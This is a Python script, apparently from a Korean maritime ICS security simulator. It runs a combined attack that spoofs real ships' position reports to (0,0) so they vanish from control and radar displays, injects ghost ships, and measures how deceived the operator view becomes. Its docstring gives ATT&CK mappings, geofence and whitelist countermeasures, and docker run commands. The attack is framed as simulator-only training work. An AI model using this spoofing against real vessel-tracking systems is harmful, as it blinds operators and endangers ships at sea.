"""
통합 시나리오 B — 실선 소거(⑥ 보고 위조) + 유령 함대(④ 유령선) — PART B · 손찬민
================================================================================
"진짜는 지우고, 가짜로 채운다" — 관제 상황인지(SA)를 양쪽에서 무너뜨리는 통합 공격.

MITRE ATT&CK for ICS : T0856(Spoof Reporting) · T0832(Manipulation of View)
STRIDE               : Spoofing

[단계]
  1) 실선 소거 : ship_a·ship_b 의 진짜 보고를 (0,0)으로 덮어써 ROC·레이더에서 사라지게 한다. (⑥-a, b_blackout)
  2) 유령 함대 : 작전구역에 유령선 다수를 주입해 '빈 화면'을 가짜 물표로 채운다. (④, b_ghost_ship)
  결과         : 관제사는 진짜 2척을 못 보고, 가짜 N척만 본다 → 완전한 기만.

[지표]
  · 사라진 실제 배 수   : ROC가 작전구역 밖(소거)으로 표시하는 등록 선박 수
  · 유령선 수           : 등록 외(가짜) 선박 수
  · 기만도(deception)   : 유령선 / (유령선 + 보이는 진짜)  — 1.0 = 화면이 전부 가짜

[대책 — hardened 오버레이로 한 번에]
  · 지오펜스(GEOFENCE_KM)   : (0,0) 소거 보고 거부 → 진짜 배 유지 → '사라진 배 0척'
  · 화이트리스트(SHIP_WHITELIST): 미등록 유령선 거부 → '유령선 0척'
  둘 다 ROC(8080)·레이더(8081)에 적용되어, 대책 ON 이면 화면엔 진짜 2척만 남는다.

※ 시뮬레이터(docker shipnet) 안에서만. 실행 전:  docker compose build attacker
  실행:
    docker compose --profile ship_b up -d --build
    docker compose run --rm attacker python attacker/b_combo_vanish_ghost.py --ghosts 8 --seconds 60
    # 대책 ON(전후 비교):
    docker compose -f docker-compose.yml -f docker-compose.hardened.yml --profile ship_b \
      run --rm attacker python attacker/b_combo_vanish_ghost.py --ghosts 8 --seconds 60
"""
import os
import time
import threading
import argparse

import c_common as cc
import b_blackout
import b_ghost_ship

REGISTERED = [s.strip() for s in os.environ.get("REGISTERED_SHIPS", "ship_a,ship_b").split(",") if s.strip()]
LIVE_SEC = float(os.environ.get("GHOST_LIVE_SEC", "6"))
AREA = (float(os.environ.get("OPAREA_LAT", "37.30")), float(os.environ.get("OPAREA_LON", "126.38")))
AREA_KM = float(os.environ.get("AREA_KM", "100"))      # 이보다 멀면 '소거(화면 밖)'로 본다


def _live(v):
    a = v.get("age") if isinstance(v, dict) else None
    return a is None or a <= LIVE_SEC


def _classify(st):
    """현재 ROC 상태 → (보이는 진짜 수, 사라진 진짜 수, 유령선 수)."""
    real_vis = real_van = 0
    for sid in REGISTERED:
        s = st.get(sid)
        if not s:
            real_van += 1                      # 아예 없음 = 화면에서 사라짐
            continue
        la, lo = s.get("lat"), s.get("lon")
        if la is None or lo is None:
            real_van += 1
            continue
        if cc.haversine_m(la, lo, AREA[0], AREA[1]) > AREA_KM * 1000.0:
            real_van += 1                      # 작전구역 밖 = 소거
        else:
            real_vis += 1
    ghosts = sum(1 for sid, v in st.items() if sid not in REGISTERED and _live(v))
    return real_vis, real_van, ghosts


def run(ghosts, seconds, radius_nm, ships, watch=3.0):
    print("=" * 64, flush=True)
    print("통합 시나리오 B — 실선 소거(⑥) + 유령 함대(④)", flush=True)
    print("=" * 64, flush=True)
    targets = [s.strip() for s in ships.split(",") if s.strip()]

    # 1) 실선 소거 (보고 위조)
    t_erase = threading.Thread(target=b_blackout.run,
                               args=(targets, seconds, 40.0, 0.0, 0.0), daemon=True)
    t_erase.start()
    print(f"[1단계·실선 소거] {targets} → (0,0) 보고 위조 시작", flush=True)

    # 2) 유령 함대 (작전구역 고정 배치: 존재하지 않는 center → 폴백 중심)
    t_ghost = threading.Thread(target=b_ghost_ship.run,
                               args=(ghosts, seconds, radius_nm, "__area__", "ghost", 1.0), daemon=True)
    t_ghost.start()
    print(f"[2단계·유령 함대] 작전구역에 유령선 {ghosts}척 주입 시작", flush=True)

    end = time.time() + seconds
    mx_van = mx_ghost = 0
    mx_decep = 0.0
    samples = 0
    while time.time() < end:
        try:
            st = cc.get_state()
        except Exception:
            st = {}
        rv, rvan, g = _classify(st)
        decep = g / (g + rv) if (g + rv) else 0.0
        mx_van = max(mx_van, rvan); mx_ghost = max(mx_ghost, g); mx_decep = max(mx_decep, decep)
        samples += 1
        print(f"    t+{int(samples*watch):>3}s  진짜 보임 {rv} · 사라짐 {rvan} · 유령선 {g:>2} · 기만도 {decep:0.2f}",
              flush=True)
        time.sleep(watch)

    time.sleep(0.5)
    print("", flush=True)
    print("-" * 64, flush=True)
    attacked = (mx_van > 0 or mx_ghost > 0)
    print(f"[결과] 사라진 진짜 배 최대 {mx_van}척 · 유령선 최대 {mx_ghost}척 · 기만도 최대 {mx_decep:0.2f}",
          flush=True)
    if attacked:
        print("       → 기만 성공: 진짜 배는 지워지고 화면은 가짜로 채워짐(상황인지 붕괴).", flush=True)
    else:
        print("       → 대책 ON: 진짜 배 유지 + 유령선 0척 → 화면엔 진짜만(기만 실패).", flush=True)
    print("-" * 64, flush=True)
    return {"attack": "combo_vanish_ghost", "vanished_max": mx_van,
            "ghosts_max": mx_ghost, "deception_max": round(mx_decep, 2),
            "registered": REGISTERED}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="통합 시나리오 B — 실선 소거(⑥) + 유령 함대(④)")
    ap.add_argument("--ghosts", type=int, default=8, help="유령선 척수")
    ap.add_argument("--seconds", type=int, default=60, help="지속 시간(초)")
    ap.add_argument("--radius-nm", type=float, default=3.0, help="유령선 분포 반경(해리)")
    ap.add_argument("--ships", default="ship_a,ship_b", help="소거할 진짜 선박 id")
    a = ap.parse_args()
    run(a.ghosts, a.seconds, a.radius_nm, a.ships)
